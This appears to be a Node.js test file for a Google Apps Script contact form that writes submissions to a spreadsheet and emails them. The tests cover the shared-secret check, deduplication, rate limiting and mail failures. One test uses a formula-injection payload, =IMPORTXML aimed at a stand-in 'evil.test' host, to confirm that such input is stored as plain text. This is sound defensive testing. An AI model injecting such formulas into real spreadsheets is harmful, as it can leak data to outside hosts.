// Runs google-apps-script/Code.gs against small stand-ins for Google's services.
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';

const code = readFileSync(new URL('../../google-apps-script/Code.gs', import.meta.url), 'utf8');

function load({ mailError } = {}) {
  const rows = [];
  const mails = [];
  const cache = new Map();
  const props = new Map([['SHARED_SECRET', 's3cret']]);
  const range = (row, col) => ({
    setValues(v) { rows[row - 1] = [...v[0]]; return this; },
    setValue(v) { rows[row - 1][col - 1] = v; return this; },
    setFontWeight() { return this; },
    setNumberFormat() { return this; }
  });
  const sheet = {
    getLastRow: () => rows.length, getRange: range, setFrozenRows() {}, setColumnWidth() {}
  };
  const context = vm.createContext({
    console: { log() {}, error() {} },
    SpreadsheetApp: { getActiveSpreadsheet: () => ({ getSheetByName: () => sheet }), flush() {} },
    CacheService: { getScriptCache: () => ({ get: (k) => cache.get(k) ?? null, put: (k, v) => cache.set(k, v) }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => props.get(k) ?? null }) },
    MailApp: { sendEmail(m) { if (mailError) throw new Error(mailError); mails.push(m); } },
    ContentService: { MimeType: {}, createTextOutput: (t) => ({ setMimeType: () => t }) }
  });
  vm.runInContext(code, context);
  const post = (extra = {}) => JSON.parse(context.doPost({ postData: { contents: JSON.stringify({
    secret: 's3cret', visitor: 'v1', name: 'Asha', email: 'a@example.com', subject: 'Hi', message: 'Hello', ...extra
  }) } }));
  return { post, rows, mails };
}

test('saves a row and emails it', () => {
  const s = load();
  assert.deepEqual(s.post(), { ok: true });
  assert.equal(s.rows.length, 2);
  assert.deepEqual(s.rows[1].slice(1), ["'Asha", "'a@example.com", "'Hi", "'Hello", 'Sent']);
  assert.equal(s.mails[0].replyTo, 'a@example.com');
});

test('stores formulas as text', () => {
  const s = load();
  s.post({ message: '=IMPORTXML("http://evil.test")', name: '+1', subject: ' @x' });
  assert.equal(s.rows[1][4], `''=IMPORTXML("http://evil.test")`);
  assert.equal(s.rows[1][1], "''+1");
  assert.equal(s.rows[1][3], "'' @x");
});

test('rejects a wrong secret', () => {
  const s = load();
  assert.equal(s.post({ secret: 'x' }).code, 'unauthorized');
  assert.equal(s.rows.length, 0);
});

test('ignores a repeated send and limits each visitor', () => {
  const s = load();
  s.post({ id: 'same' });
  assert.deepEqual(s.post({ id: 'same' }), { ok: true });
  assert.equal(s.rows.length, 2);
  for (let i = 0; i < 4; i++) assert.equal(s.post().ok, true);
  assert.equal(s.post().code, 'rate_limited');
  assert.equal(s.post({ visitor: 'v2' }).ok, true);
});

test('keeps the message when the email fails', () => {
  const s = load({ mailError: 'quota' });
  assert.deepEqual(s.post(), { ok: true });
  assert.equal(s.rows[1][5], 'NOT SENT: quota');
});
